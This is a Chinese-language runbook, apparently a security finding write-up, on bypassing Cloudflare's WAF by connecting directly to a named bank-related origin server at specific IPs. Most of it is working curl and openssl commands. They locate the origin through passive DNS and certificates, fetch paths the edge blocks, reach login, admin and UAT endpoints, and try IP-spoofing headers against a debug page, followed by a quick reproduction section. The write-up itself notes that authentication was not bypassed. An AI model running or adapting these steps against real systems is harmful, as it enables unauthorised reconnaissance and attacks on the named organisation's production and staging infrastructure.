# Cloudflare 源站直连 → 绕过边缘路径级 403 与全部 WAF

## 0. 前置条件
- 目标域名在 Cloudflare 后面，且**至少有一条路径在 CF 上被 403 / Managed Challenge**（说明边缘有策略，绕过才有价值）。
- 能确定源站 IP（证书 SAN/CN 反查、passive DNS、同段扫描、历史 DNS）。
- 源站 443 对公网开放（未按 Cloudflare 回源 IP 段做 ACL）——这是本条的根因。
- 客户端能保持 `SNI = Host = 真实域名`；源站 Apache/nginx 靠 SNI/vhost 分流，SNI 写错会拿到默认站点或 404。

## 1. 找源站（passive DNS + 证书）
```bash
# 历史解析
curl -sS "https://api.mnemonic.no/pdns/v3/<目标域名>" | jq '.data[] | {rrtype, answer}'
# 同段逐个验证书，找带 *.webfg.com 之类的段
for ip in 185.2.150.{167,168,174}; do
  echo "== $ip"
  timeout 5 openssl s_client -connect $ip:443 -servername <目标域名> </dev/null 2>/dev/null \
    | openssl x509 -noout -subject -issuer -dates 2>/dev/null
done
```
判据：证书 `subject=CN = *.webfg.com`（或目标主域通配）且未过期 → 该 IP 承载该业务。

## 2. 基线对照（先证明「是边缘拦」而不是「端点不存在」）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
# 走 Cloudflare
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' -A "$UA" \
  'https://ibercaja.webfg.com/js/routing?callback=fos.Router.setData'
# 期望 403（CF 路径级行政规则），响应头含 cf-ray / Server: cloudflare
```

## 3. 直连源站（关键一步）
```bash
# 有本机代理时用 --connect-to（--resolve 会被代理按 Host 分流而失效）
curl -k -sS -D- -A "$UA" \
  --resolve ibercaja.webfg.com:443:185.2.150.167 \
  'https://ibercaja.webfg.com/js/routing?callback=fos.Router.setData'
```
命中判据（缺一不可，缺任何一条说明打的不是该源站）：
- `HTTP/1.1 200 OK`，`Server: Apache`，且**带自定义 `servertag: mad02front02prod`**（Cloudflare 不会注入这种头）；
- 正文以 `/**/fos.Router.setData({` 开头，约 45KB，解析出 267 条路由。

```bash
# 登录链绕过 CF 直接暴露
curl -k -sS -D- --resolve ibercaja.webfg.com:443:185.2.150.167 \
  'https://ibercaja.webfg.com/login'
# 期望 302 Location: https://fsi.ibercaja.es/adfs/ls/idpinitiatedsignon.htm
```

## 4. 同段/预发环境一并验证（暴露往往不止一台）
```bash
# 同段另一端口
curl -k -sS -D- --resolve ibercaja.webfg.com:80:185.2.150.168 'http://ibercaja.webfg.com/'
# UAT 源站
curl -k -sS -D- --resolve sgv-uat.ibercaja.es:443:185.2.150.174 'https://sgv-uat.ibercaja.es/'
# 期望 401 Unauthorized / servertag: front02uat（能直连即成立）
```

## 5. 界定影响上限（必做，避免夸大定级）
```bash
# 管理写端点：可直达应用层，但仍强制认证
curl -k -sS -D- --resolve ibercaja.webfg.com:443:185.2.150.167 -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' --data 'test=1' \
  'https://ibercaja.webfg.com/consola/consolaAdmin/save-grants-ooff'
# → 302 Location: http://ibercaja.webfg.com/login  ⇒ 无未授权写入

# Symfony 调试面：REMOTE_ADDR 守卫，10 种 IP 伪造头全部无效
for h in X-Forwarded-For X-Real-IP Client-IP Forwarded CF-Connecting-IP \
         X-Client-IP True-Client-IP X-Originating-IP X-Remote-IP X-Remote-Addr; do
  printf '%-20s ' "$h"
  curl -k -s -o /dev/null -w '%{http_code} %{size_download}\n' \
    --resolve ibercaja.webfg.com:443:185.2.150.167 -H "$h: 127.0.0.1" \
    'https://ibercaja.webfg.com/app_dev.php'
done
# → 全部 403 / 80B "You are not allowed to access this file..."
```

## 6. 结论口径
- **成立**：CF 上 403 的路径在源站 200 且带源站特征头；证书匹配；UAT 同样可直连。
- **影响**：Cloudflare 的 WAF、限速、机器人防护、路径级行政规则对该目标全部失效，攻击者可对生产与预发管理台做不受限的任意载荷/模糊测试，并获取 CF 上被刻意隐藏的资源（路由表、登录链、管理端点清单）。
- **不成立/需降级的说法**：应用层鉴权未被绕过（管理端点恒 302 /login）、调试面未被 IP 伪造头击穿、SAML ACS 无差分（恒 500 / 错误码 4454）。这些必须写进报告，否则会被复核打回。

## 7. 常见失败原因
| 现象 | 原因 |
|---|---|
| 直连返回 CF 页面 / cf-ray 头 | 没走源站：DNS 仍解析到 CF，`--resolve` 没生效（或走了 HTTP 代理） |
| 000 / 超时 | 源站按回源 IP 段 ACL，或本地出口被封；换 `--noproxy '*'` / 换出口 |
| 404 或默认站点页 | SNI 不对（`--resolve` 的域名与 `Host` 不一致），或该 IP 不是该 vhost 的主机 |
| 200 但是 SPA index.html | 命中前端回退页，不是真实端点；看正文前缀/Content-Type |
| 只有部分路径 200 | CF 规则是按路径配的，逐条比对 CF 403 与源站 200 才说明绕过 |

## 8. 复现命令速记
```bash
IP=185.2.150.167; H=ibercaja.webfg.com
curl -k -sS -D- --resolve $H:443:$IP "https://$H/js/routing?callback=fos.Router.setData"
```